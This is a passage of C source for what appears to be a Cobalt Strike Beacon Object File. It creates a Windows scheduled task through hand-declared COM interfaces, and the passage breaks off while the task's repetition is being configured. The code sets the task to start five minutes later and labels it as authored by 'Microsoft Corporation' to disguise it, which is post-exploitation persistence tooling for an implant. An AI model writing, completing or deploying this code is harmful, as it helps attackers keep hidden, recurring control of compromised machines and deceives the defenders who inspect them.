#include <windows.h>
#include <stdio.h>
#include "beacon.h"

// COM/Task Scheduler imports
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoInitializeEx(LPVOID, DWORD);
DECLSPEC_IMPORT VOID WINAPI OLE32$CoUninitialize();
DECLSPEC_IMPORT HRESULT WINAPI OLE32$CoCreateInstance(REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID*);
DECLSPEC_IMPORT BSTR WINAPI OleAut32$SysAllocString(const OLECHAR*);
DECLSPEC_IMPORT VOID WINAPI OleAut32$SysFreeString(BSTR);
DECLSPEC_IMPORT VOID WINAPI OleAut32$VariantInit(VARIANTARG*);
DECLSPEC_IMPORT HRESULT WINAPI OleAut32$VariantClear(VARIANTARG*);

// String functions
DECLSPEC_IMPORT int WINAPI MSVCRT$sprintf(char*, const char*, ...);
DECLSPEC_IMPORT int WINAPI MSVCRT$swprintf(wchar_t*, const wchar_t*, ...);

// Time functions
DECLSPEC_IMPORT VOID WINAPI KERNEL32$GetLocalTime(LPSYSTEMTIME);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$SystemTimeToFileTime(const SYSTEMTIME*, LPFILETIME);
DECLSPEC_IMPORT BOOL WINAPI KERNEL32$FileTimeToSystemTime(const FILETIME*, LPSYSTEMTIME);

// Task Scheduler COM GUIDs
static const GUID CLSID_TaskScheduler = {0x0f87369f, 0xa4e5, 0x4cfc, {0xbd, 0x3e, 0x73, 0xe6, 0x15, 0x45, 0x72, 0xdd}};
static const GUID IID_ITaskService = {0x2faba4c7, 0x4da9, 0x4013, {0x96, 0x97, 0x20, 0xcc, 0x3f, 0xd4, 0x0f, 0x85}};
static const GUID IID_ITaskFolder = {0x8cfac062, 0xa080, 0x4c15, {0x9a, 0x88, 0xaa, 0x7c, 0x2a, 0xf8, 0x0d, 0xfc}};
static const GUID IID_ITaskDefinition = {0xf5bc8fc5, 0x536d, 0x4f77, {0xb8, 0x52, 0xfb, 0xc1, 0x35, 0x6f, 0xde, 0xb6}};
static const GUID IID_IRegistrationInfo = {0x416d8b73, 0xcb41, 0x4ea1, {0x80, 0x5c, 0x9b, 0xe9, 0xa5, 0xac, 0x4a, 0x74}};
static const GUID IID_IPrincipal = {0xd98d51e5, 0xc9b4, 0x496a, {0xa9, 0xc1, 0x18, 0x98, 0x02, 0x61, 0xcf, 0x0f}};
static const GUID IID_ITaskSettings = {0x8fd4711d, 0x2d02, 0x4c8c, {0x87, 0xe3, 0xef, 0xf6, 0x99, 0xde, 0x12, 0x7e}};
static const GUID IID_ITriggerCollection = {0x85df5081, 0x1b24, 0x4f32, {0x87, 0x8a, 0xd9, 0xd1, 0x4d, 0xf4, 0xcb, 0x77}};
static const GUID IID_ITrigger = {0x09941815, 0xea89, 0x4b5b, {0x89, 0xe0, 0x2a, 0x77, 0x38, 0x01, 0xfa, 0xc3}};
static const GUID IID_ITimeTrigger = {0xb45747e0, 0xeba7, 0x4276, {0x9f, 0x29, 0x85, 0xc5, 0xbb, 0x30, 0x00, 0x06}};
static const GUID IID_IRepetitionPattern = {0x7fb9acf1, 0x26be, 0x400e, {0x85, 0xb5, 0x29, 0x4b, 0x9c, 0x75, 0xdf, 0xd6}};
static const GUID IID_IActionCollection = {0x02820e19, 0x7b98, 0x4ed2, {0xb2, 0xe8, 0xfd, 0xcc, 0xce, 0xff, 0x61, 0x9b}};
static const GUID IID_IAction = {0xbae54997, 0x48b1, 0x4cbe, {0x99, 0x65, 0xd6, 0xbe, 0x26, 0x3e, 0xbe, 0xa4}};
static const GUID IID_IExecAction = {0x4c3d624d, 0xfd6b, 0x49a3, {0xb9, 0xb7, 0x09, 0xcb, 0x3c, 0xd3, 0xf0, 0x47}};
static const GUID IID_IRegisteredTask = {0x9c86f320, 0xdee3, 0x4dd1, {0xb9, 0x72, 0xa3, 0x03, 0xf2, 0x6b, 0x06, 0x1e}};

// Task Scheduler enums and constants
#define TASK_CREATE_OR_UPDATE 6
#define TASK_LOGON_INTERACTIVE_TOKEN 3
#define TASK_RUNLEVEL_LUA 0
#define TASK_TRIGGER_TIME 1
#define TASK_ACTION_EXEC 0

// Forward declarations for vtables
typedef struct ITaskServiceVtbl ITaskServiceVtbl;
typedef struct ITaskFolderVtbl ITaskFolderVtbl;
typedef struct ITaskDefinitionVtbl ITaskDefinitionVtbl;
typedef struct IRegistrationInfoVtbl IRegistrationInfoVtbl;
typedef struct IPrincipalVtbl IPrincipalVtbl;
typedef struct ITaskSettingsVtbl ITaskSettingsVtbl;
typedef struct ITriggerCollectionVtbl ITriggerCollectionVtbl;
typedef struct ITriggerVtbl ITriggerVtbl;
typedef struct ITimeTriggerVtbl ITimeTriggerVtbl;
typedef struct IRepetitionPatternVtbl IRepetitionPatternVtbl;
typedef struct IActionCollectionVtbl IActionCollectionVtbl;
typedef struct IActionVtbl IActionVtbl;
typedef struct IExecActionVtbl IExecActionVtbl;
typedef struct IRegisteredTaskVtbl IRegisteredTaskVtbl;

typedef struct {
    ITaskServiceVtbl *lpVtbl;
} ITaskService;

typedef struct {
    ITaskFolderVtbl *lpVtbl;
} ITaskFolder;

typedef struct {
    ITaskDefinitionVtbl *lpVtbl;
} ITaskDefinition;

typedef struct {
    IRegistrationInfoVtbl *lpVtbl;
} IRegistrationInfo;

typedef struct {
    IPrincipalVtbl *lpVtbl;
} IPrincipal;

typedef struct {
    ITaskSettingsVtbl *lpVtbl;
} ITaskSettings;

typedef struct {
    ITriggerCollectionVtbl *lpVtbl;
} ITriggerCollection;

typedef struct {
    ITriggerVtbl *lpVtbl;
} ITrigger;

typedef struct {
    ITimeTriggerVtbl *lpVtbl;
} ITimeTrigger;

typedef struct {
    IRepetitionPatternVtbl *lpVtbl;
} IRepetitionPattern;

typedef struct {
    IActionCollectionVtbl *lpVtbl;
} IActionCollection;

typedef struct {
    IActionVtbl *lpVtbl;
} IAction;

typedef struct {
    IExecActionVtbl *lpVtbl;
} IExecAction;

typedef struct {
    IRegisteredTaskVtbl *lpVtbl;
} IRegisteredTask;

// Minimal vtable definitions
struct ITaskServiceVtbl {
    HRESULT (*QueryInterface)(ITaskService*, REFIID, void**);
    ULONG (*AddRef)(ITaskService*);
    ULONG (*Release)(ITaskService*);
    HRESULT (*GetTypeInfoCount)(ITaskService*, UINT*);
    HRESULT (*GetTypeInfo)(ITaskService*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITaskService*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITaskService*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*GetFolder)(ITaskService*, BSTR, ITaskFolder**);
    HRESULT (*GetRunningTasks)(ITaskService*, LONG, void**);
    HRESULT (*NewTask)(ITaskService*, DWORD, ITaskDefinition**);
    HRESULT (*Connect)(ITaskService*, VARIANT, VARIANT, VARIANT, VARIANT);
    HRESULT (*get_Connected)(ITaskService*, VARIANT_BOOL*);
    HRESULT (*get_TargetServer)(ITaskService*, BSTR*);
    HRESULT (*get_ConnectedUser)(ITaskService*, BSTR*);
    HRESULT (*get_ConnectedDomain)(ITaskService*, BSTR*);
    HRESULT (*get_HighestVersion)(ITaskService*, DWORD*);
};

struct ITaskFolderVtbl {
    HRESULT (*QueryInterface)(ITaskFolder*, REFIID, void**);
    ULONG (*AddRef)(ITaskFolder*);
    ULONG (*Release)(ITaskFolder*);
    HRESULT (*GetTypeInfoCount)(ITaskFolder*, UINT*);
    HRESULT (*GetTypeInfo)(ITaskFolder*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITaskFolder*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITaskFolder*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Name)(ITaskFolder*, BSTR*);
    HRESULT (*get_Path)(ITaskFolder*, BSTR*);
    HRESULT (*GetFolder)(ITaskFolder*, BSTR, ITaskFolder**);
    HRESULT (*GetFolders)(ITaskFolder*, LONG, void**);
    HRESULT (*CreateFolder)(ITaskFolder*, BSTR, VARIANT, ITaskFolder**);
    HRESULT (*DeleteFolder)(ITaskFolder*, BSTR, LONG);
    HRESULT (*GetTask)(ITaskFolder*, BSTR, IRegisteredTask**);
    HRESULT (*GetTasks)(ITaskFolder*, LONG, void**);
    HRESULT (*DeleteTask)(ITaskFolder*, BSTR, LONG);
    HRESULT (*RegisterTask)(ITaskFolder*, BSTR, BSTR, LONG, VARIANT, VARIANT, LONG, VARIANT, IRegisteredTask**);
    HRESULT (*RegisterTaskDefinition)(ITaskFolder*, BSTR, ITaskDefinition*, LONG, VARIANT, VARIANT, LONG, VARIANT, IRegisteredTask**);
    HRESULT (*GetSecurityDescriptor)(ITaskFolder*, LONG, BSTR*);
    HRESULT (*SetSecurityDescriptor)(ITaskFolder*, BSTR, LONG);
};

struct ITaskDefinitionVtbl {
    HRESULT (*QueryInterface)(ITaskDefinition*, REFIID, void**);
    ULONG (*AddRef)(ITaskDefinition*);
    ULONG (*Release)(ITaskDefinition*);
    HRESULT (*GetTypeInfoCount)(ITaskDefinition*, UINT*);
    HRESULT (*GetTypeInfo)(ITaskDefinition*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITaskDefinition*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITaskDefinition*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_RegistrationInfo)(ITaskDefinition*, IRegistrationInfo**);
    HRESULT (*put_RegistrationInfo)(ITaskDefinition*, IRegistrationInfo*);
    HRESULT (*get_Triggers)(ITaskDefinition*, ITriggerCollection**);
    HRESULT (*put_Triggers)(ITaskDefinition*, ITriggerCollection*);
    HRESULT (*get_Settings)(ITaskDefinition*, ITaskSettings**);
    HRESULT (*put_Settings)(ITaskDefinition*, ITaskSettings*);
    HRESULT (*get_Data)(ITaskDefinition*, BSTR*);
    HRESULT (*put_Data)(ITaskDefinition*, BSTR);
    HRESULT (*get_Principal)(ITaskDefinition*, IPrincipal**);
    HRESULT (*put_Principal)(ITaskDefinition*, IPrincipal*);
    HRESULT (*get_Actions)(ITaskDefinition*, IActionCollection**);
    HRESULT (*put_Actions)(ITaskDefinition*, IActionCollection*);
    HRESULT (*get_XmlText)(ITaskDefinition*, BSTR*);
    HRESULT (*put_XmlText)(ITaskDefinition*, BSTR);
};

struct IRegistrationInfoVtbl {
    HRESULT (*QueryInterface)(IRegistrationInfo*, REFIID, void**);
    ULONG (*AddRef)(IRegistrationInfo*);
    ULONG (*Release)(IRegistrationInfo*);
    HRESULT (*GetTypeInfoCount)(IRegistrationInfo*, UINT*);
    HRESULT (*GetTypeInfo)(IRegistrationInfo*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IRegistrationInfo*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IRegistrationInfo*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Description)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_Description)(IRegistrationInfo*, BSTR);
    HRESULT (*get_Author)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_Author)(IRegistrationInfo*, BSTR);
    HRESULT (*get_Version)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_Version)(IRegistrationInfo*, BSTR);
    HRESULT (*get_Date)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_Date)(IRegistrationInfo*, BSTR);
    HRESULT (*get_Documentation)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_Documentation)(IRegistrationInfo*, BSTR);
    HRESULT (*get_XmlText)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_XmlText)(IRegistrationInfo*, BSTR);
    HRESULT (*get_URI)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_URI)(IRegistrationInfo*, BSTR);
    HRESULT (*get_SecurityDescriptor)(IRegistrationInfo*, VARIANT*);
    HRESULT (*put_SecurityDescriptor)(IRegistrationInfo*, VARIANT);
    HRESULT (*get_Source)(IRegistrationInfo*, BSTR*);
    HRESULT (*put_Source)(IRegistrationInfo*, BSTR);
};

struct IPrincipalVtbl {
    HRESULT (*QueryInterface)(IPrincipal*, REFIID, void**);
    ULONG (*AddRef)(IPrincipal*);
    ULONG (*Release)(IPrincipal*);
    HRESULT (*GetTypeInfoCount)(IPrincipal*, UINT*);
    HRESULT (*GetTypeInfo)(IPrincipal*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IPrincipal*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IPrincipal*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Id)(IPrincipal*, BSTR*);
    HRESULT (*put_Id)(IPrincipal*, BSTR);
    HRESULT (*get_DisplayName)(IPrincipal*, BSTR*);
    HRESULT (*put_DisplayName)(IPrincipal*, BSTR);
    HRESULT (*get_UserId)(IPrincipal*, BSTR*);
    HRESULT (*put_UserId)(IPrincipal*, BSTR);
    HRESULT (*get_LogonType)(IPrincipal*, int*);
    HRESULT (*put_LogonType)(IPrincipal*, int);
    HRESULT (*get_GroupId)(IPrincipal*, BSTR*);
    HRESULT (*put_GroupId)(IPrincipal*, BSTR);
    HRESULT (*get_RunLevel)(IPrincipal*, int*);
    HRESULT (*put_RunLevel)(IPrincipal*, int);
};

struct ITaskSettingsVtbl {
    HRESULT (*QueryInterface)(ITaskSettings*, REFIID, void**);
    ULONG (*AddRef)(ITaskSettings*);
    ULONG (*Release)(ITaskSettings*);
    HRESULT (*GetTypeInfoCount)(ITaskSettings*, UINT*);
    HRESULT (*GetTypeInfo)(ITaskSettings*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITaskSettings*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITaskSettings*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_AllowDemandStart)(ITaskSettings*, VARIANT_BOOL*);
    HRESULT (*put_AllowDemandStart)(ITaskSettings*, VARIANT_BOOL);
    HRESULT (*get_RestartInterval)(ITaskSettings*, BSTR*);
    HRESULT (*put_RestartInterval)(ITaskSettings*, BSTR);
    HRESULT (*get_RestartCount)(ITaskSettings*, int*);
    HRESULT (*put_RestartCount)(ITaskSettings*, int);
    HRESULT (*get_MultipleInstances)(ITaskSettings*, int*);
    HRESULT (*put_MultipleInstances)(ITaskSettings*, int);
    HRESULT (*get_StopIfGoingOnBatteries)(ITaskSettings*, VARIANT_BOOL*);
    HRESULT (*put_StopIfGoingOnBatteries)(ITaskSettings*, VARIANT_BOOL);
    HRESULT (*get_DisallowStartIfOnBatteries)(ITaskSettings*, VARIANT_BOOL*);
    HRESULT (*put_DisallowStartIfOnBatteries)(ITaskSettings*, VARIANT_BOOL);
    HRESULT (*get_AllowHardTerminate)(ITaskSettings*, VARIANT_BOOL*);
    HRESULT (*put_AllowHardTerminate)(ITaskSettings*, VARIANT_BOOL);
    HRESULT (*get_StartWhenAvailable)(ITaskSettings*, VARIANT_BOOL*);
    HRESULT (*put_StartWhenAvailable)(ITaskSettings*, VARIANT_BOOL);
    HRESULT (*get_XmlText)(ITaskSettings*, BSTR*);
    HRESULT (*put_XmlText)(ITaskSettings*, BSTR);
};

struct ITriggerCollectionVtbl {
    HRESULT (*QueryInterface)(ITriggerCollection*, REFIID, void**);
    ULONG (*AddRef)(ITriggerCollection*);
    ULONG (*Release)(ITriggerCollection*);
    HRESULT (*GetTypeInfoCount)(ITriggerCollection*, UINT*);
    HRESULT (*GetTypeInfo)(ITriggerCollection*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITriggerCollection*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITriggerCollection*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Count)(ITriggerCollection*, long*);
    HRESULT (*get_Item)(ITriggerCollection*, long, ITrigger**);
    HRESULT (*get__NewEnum)(ITriggerCollection*, IUnknown**);
    HRESULT (*Create)(ITriggerCollection*, int, ITrigger**);
    HRESULT (*Remove)(ITriggerCollection*, VARIANT);
    HRESULT (*Clear)(ITriggerCollection*);
};

struct ITriggerVtbl {
    HRESULT (*QueryInterface)(ITrigger*, REFIID, void**);
    ULONG (*AddRef)(ITrigger*);
    ULONG (*Release)(ITrigger*);
    HRESULT (*GetTypeInfoCount)(ITrigger*, UINT*);
    HRESULT (*GetTypeInfo)(ITrigger*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITrigger*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITrigger*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Type)(ITrigger*, int*);
    HRESULT (*get_Id)(ITrigger*, BSTR*);
    HRESULT (*put_Id)(ITrigger*, BSTR);
    HRESULT (*get_Repetition)(ITrigger*, IRepetitionPattern**);
    HRESULT (*put_Repetition)(ITrigger*, IRepetitionPattern*);
    HRESULT (*get_ExecutionTimeLimit)(ITrigger*, BSTR*);
    HRESULT (*put_ExecutionTimeLimit)(ITrigger*, BSTR);
    HRESULT (*get_StartBoundary)(ITrigger*, BSTR*);
    HRESULT (*put_StartBoundary)(ITrigger*, BSTR);
    HRESULT (*get_EndBoundary)(ITrigger*, BSTR*);
    HRESULT (*put_EndBoundary)(ITrigger*, BSTR);
    HRESULT (*get_Enabled)(ITrigger*, VARIANT_BOOL*);
    HRESULT (*put_Enabled)(ITrigger*, VARIANT_BOOL);
};

struct ITimeTriggerVtbl {
    HRESULT (*QueryInterface)(ITimeTrigger*, REFIID, void**);
    ULONG (*AddRef)(ITimeTrigger*);
    ULONG (*Release)(ITimeTrigger*);
    HRESULT (*GetTypeInfoCount)(ITimeTrigger*, UINT*);
    HRESULT (*GetTypeInfo)(ITimeTrigger*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(ITimeTrigger*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(ITimeTrigger*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Type)(ITimeTrigger*, int*);
    HRESULT (*get_Id)(ITimeTrigger*, BSTR*);
    HRESULT (*put_Id)(ITimeTrigger*, BSTR);
    HRESULT (*get_Repetition)(ITimeTrigger*, IRepetitionPattern**);
    HRESULT (*put_Repetition)(ITimeTrigger*, IRepetitionPattern*);
    HRESULT (*get_ExecutionTimeLimit)(ITimeTrigger*, BSTR*);
    HRESULT (*put_ExecutionTimeLimit)(ITimeTrigger*, BSTR);
    HRESULT (*get_StartBoundary)(ITimeTrigger*, BSTR*);
    HRESULT (*put_StartBoundary)(ITimeTrigger*, BSTR);
    HRESULT (*get_EndBoundary)(ITimeTrigger*, BSTR*);
    HRESULT (*put_EndBoundary)(ITimeTrigger*, BSTR);
    HRESULT (*get_Enabled)(ITimeTrigger*, VARIANT_BOOL*);
    HRESULT (*put_Enabled)(ITimeTrigger*, VARIANT_BOOL);
    HRESULT (*get_RandomDelay)(ITimeTrigger*, BSTR*);
    HRESULT (*put_RandomDelay)(ITimeTrigger*, BSTR);
};

struct IRepetitionPatternVtbl {
    HRESULT (*QueryInterface)(IRepetitionPattern*, REFIID, void**);
    ULONG (*AddRef)(IRepetitionPattern*);
    ULONG (*Release)(IRepetitionPattern*);
    HRESULT (*GetTypeInfoCount)(IRepetitionPattern*, UINT*);
    HRESULT (*GetTypeInfo)(IRepetitionPattern*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IRepetitionPattern*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IRepetitionPattern*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Interval)(IRepetitionPattern*, BSTR*);
    HRESULT (*put_Interval)(IRepetitionPattern*, BSTR);
    HRESULT (*get_Duration)(IRepetitionPattern*, BSTR*);
    HRESULT (*put_Duration)(IRepetitionPattern*, BSTR);
    HRESULT (*get_StopAtDurationEnd)(IRepetitionPattern*, VARIANT_BOOL*);
    HRESULT (*put_StopAtDurationEnd)(IRepetitionPattern*, VARIANT_BOOL);
};

struct IActionCollectionVtbl {
    HRESULT (*QueryInterface)(IActionCollection*, REFIID, void**);
    ULONG (*AddRef)(IActionCollection*);
    ULONG (*Release)(IActionCollection*);
    HRESULT (*GetTypeInfoCount)(IActionCollection*, UINT*);
    HRESULT (*GetTypeInfo)(IActionCollection*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IActionCollection*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IActionCollection*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Count)(IActionCollection*, long*);
    HRESULT (*get_Item)(IActionCollection*, long, IAction**);
    HRESULT (*get__NewEnum)(IActionCollection*, IUnknown**);
    HRESULT (*get_XmlText)(IActionCollection*, BSTR*);
    HRESULT (*put_XmlText)(IActionCollection*, BSTR);
    HRESULT (*Create)(IActionCollection*, int, IAction**);
    HRESULT (*Remove)(IActionCollection*, VARIANT);
    HRESULT (*Clear)(IActionCollection*);
    HRESULT (*get_Context)(IActionCollection*, BSTR*);
    HRESULT (*put_Context)(IActionCollection*, BSTR);
};

struct IActionVtbl {
    HRESULT (*QueryInterface)(IAction*, REFIID, void**);
    ULONG (*AddRef)(IAction*);
    ULONG (*Release)(IAction*);
    HRESULT (*GetTypeInfoCount)(IAction*, UINT*);
    HRESULT (*GetTypeInfo)(IAction*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IAction*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IAction*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Id)(IAction*, BSTR*);
    HRESULT (*put_Id)(IAction*, BSTR);
    HRESULT (*get_Type)(IAction*, int*);
};

struct IExecActionVtbl {
    HRESULT (*QueryInterface)(IExecAction*, REFIID, void**);
    ULONG (*AddRef)(IExecAction*);
    ULONG (*Release)(IExecAction*);
    HRESULT (*GetTypeInfoCount)(IExecAction*, UINT*);
    HRESULT (*GetTypeInfo)(IExecAction*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IExecAction*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IExecAction*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
    HRESULT (*get_Id)(IExecAction*, BSTR*);
    HRESULT (*put_Id)(IExecAction*, BSTR);
    HRESULT (*get_Type)(IExecAction*, int*);
    HRESULT (*get_Path)(IExecAction*, BSTR*);
    HRESULT (*put_Path)(IExecAction*, BSTR);
    HRESULT (*get_Arguments)(IExecAction*, BSTR*);
    HRESULT (*put_Arguments)(IExecAction*, BSTR);
    HRESULT (*get_WorkingDirectory)(IExecAction*, BSTR*);
    HRESULT (*put_WorkingDirectory)(IExecAction*, BSTR);
};

struct IRegisteredTaskVtbl {
    HRESULT (*QueryInterface)(IRegisteredTask*, REFIID, void**);
    ULONG (*AddRef)(IRegisteredTask*);
    ULONG (*Release)(IRegisteredTask*);
    HRESULT (*GetTypeInfoCount)(IRegisteredTask*, UINT*);
    HRESULT (*GetTypeInfo)(IRegisteredTask*, UINT, LCID, void**);
    HRESULT (*GetIDsOfNames)(IRegisteredTask*, REFIID, LPOLESTR*, UINT, LCID, DISPID*);
    HRESULT (*Invoke)(IRegisteredTask*, DISPID, REFIID, LCID, WORD, DISPPARAMS*, VARIANT*, EXCEPINFO*, UINT*);
};

void go(char* args, int len) {
    HRESULT hr;
    ITaskService* pService = NULL;
    ITaskFolder* pRootFolder = NULL;
    ITaskDefinition* pTask = NULL;
    IRegistrationInfo* pRegInfo = NULL;
    IPrincipal* pPrincipal = NULL;
    ITaskSettings* pSettings = NULL;
    ITriggerCollection* pTriggerCollection = NULL;
    ITrigger* pTrigger = NULL;
    ITimeTrigger* pTimeTrigger = NULL;
    IRepetitionPattern* pRepetitionPattern = NULL;
    IActionCollection* pActionCollection = NULL;
    IAction* pAction = NULL;
    IExecAction* pExecAction = NULL;
    IRegisteredTask* pRegisteredTask = NULL;
    
    BSTR bstrTaskName = NULL;
    BSTR bstrExecutable = NULL;
    BSTR bstrStartBoundary = NULL;
    BSTR bstrAuthor = NULL;
    BSTR bstrRoot = NULL;
    BSTR bstrInterval = NULL;
    VARIANT varPassword;
    VARIANT vtEmpty;
    
    SYSTEMTIME st;
    FILETIME ft, ftNew;
    ULARGE_INTEGER uli;
    wchar_t wszStartTime[64];
    
    OleAut32$VariantInit(&varPassword);
    OleAut32$VariantInit(&vtEmpty);
    varPassword.vt = VT_EMPTY;
    vtEmpty.vt = VT_EMPTY;
    
    // Get current local time
    KERNEL32$GetLocalTime(&st);
    
    // Convert SYSTEMTIME to FILETIME
    KERNEL32$SystemTimeToFileTime(&st, &ft);
    
    // Convert FILETIME to ULARGE_INTEGER for arithmetic
    uli.LowPart = ft.dwLowDateTime;
    uli.HighPart = ft.dwHighDateTime;
    
    // Add 5 minutes (5 * 60 seconds * 10,000,000 100-nanosecond intervals)
    uli.QuadPart += (ULONGLONG)5 * 60 * 10000000;
    
    // Convert back to FILETIME
    ftNew.dwLowDateTime = uli.LowPart;
    ftNew.dwHighDateTime = uli.HighPart;
    
    // Convert back to SYSTEMTIME
    KERNEL32$FileTimeToSystemTime(&ftNew, &st);
    
    // Format as ISO 8601: YYYY-MM-DDTHH:MM:SS
    MSVCRT$swprintf(wszStartTime, L"%04d-%02d-%02dT%02d:%02d:%02d",
                    st.wYear, st.wMonth, st.wDay,
                    st.wHour, st.wMinute, st.wSecond);
    
    BeaconPrintf(CALLBACK_OUTPUT, "[*] Scheduled start time: %S\n", wszStartTime);
    
    // Initialize COM
    hr = OLE32$CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] CoInitializeEx failed: 0x%x\n", hr);
        return;
    }
    
    // Create Task Service instance
    hr = OLE32$CoCreateInstance(&CLSID_TaskScheduler, NULL, CLSCTX_INPROC_SERVER, 
                                 &IID_ITaskService, (void**)&pService);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create Task Service: 0x%x\n", hr);
        goto cleanup;
    }
    
    // Connect to Task Service
    hr = pService->lpVtbl->Connect(pService, vtEmpty, vtEmpty, vtEmpty, vtEmpty);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to connect to Task Service: 0x%x\n", hr);
        goto cleanup;
    }
    
    // Get root folder
    bstrRoot = OleAut32$SysAllocString(L"\\");
    hr = pService->lpVtbl->GetFolder(pService, bstrRoot, &pRootFolder);
    
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get root folder: 0x%x\n", hr);
        goto cleanup;
    }
    
    // Create task definition
    hr = pService->lpVtbl->NewTask(pService, 0, &pTask);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create task definition: 0x%x\n", hr);
        goto cleanup;
    }
    
    // Set registration info
    hr = pTask->lpVtbl->get_RegistrationInfo(pTask, &pRegInfo);
    if (SUCCEEDED(hr)) {
        bstrAuthor = OleAut32$SysAllocString(L"Microsoft Corporation");
        pRegInfo->lpVtbl->put_Author(pRegInfo, bstrAuthor);
    }
    
    // Set principal (user context)
    hr = pTask->lpVtbl->get_Principal(pTask, &pPrincipal);
    if (SUCCEEDED(hr)) {
        pPrincipal->lpVtbl->put_LogonType(pPrincipal, TASK_LOGON_INTERACTIVE_TOKEN);
        pPrincipal->lpVtbl->put_RunLevel(pPrincipal, TASK_RUNLEVEL_LUA);
    }
    
    // Set task settings
    hr = pTask->lpVtbl->get_Settings(pTask, &pSettings);
    if (SUCCEEDED(hr)) {
        pSettings->lpVtbl->put_StartWhenAvailable(pSettings, VARIANT_TRUE);
        pSettings->lpVtbl->put_DisallowStartIfOnBatteries(pSettings, VARIANT_FALSE);
    }
    
    // Create time trigger
    hr = pTask->lpVtbl->get_Triggers(pTask, &pTriggerCollection);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to get trigger collection: 0x%x\n", hr);
        goto cleanup;
    }
    
    hr = pTriggerCollection->lpVtbl->Create(pTriggerCollection, TASK_TRIGGER_TIME, &pTrigger);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Failed to create trigger: 0x%x\n", hr);
        goto cleanup;
    }
    
    hr = pTrigger->lpVtbl->QueryInterface(pTrigger, &IID_ITimeTrigger, (void**)&pTimeTrigger);
    if (SUCCEEDED(hr)) {
        // Set the start time
        bstrStartBoundary = OleAut32$SysAllocString(wszStartTime);
        pTimeTrigger->lpVtbl->put_StartBoundary(pTimeTrigger, bstrStartBoundary);
        pTimeTrigger->lpVtbl->put_Enabled(pTimeTrigger, VARIANT_TRUE);
        
        // Get the repetition pattern
        hr = pTimeTrigger->lpVtbl->get_Repetition(pTimeTrigger, &pRepetitionPattern);
        if (SUCCEEDED(hr)) {
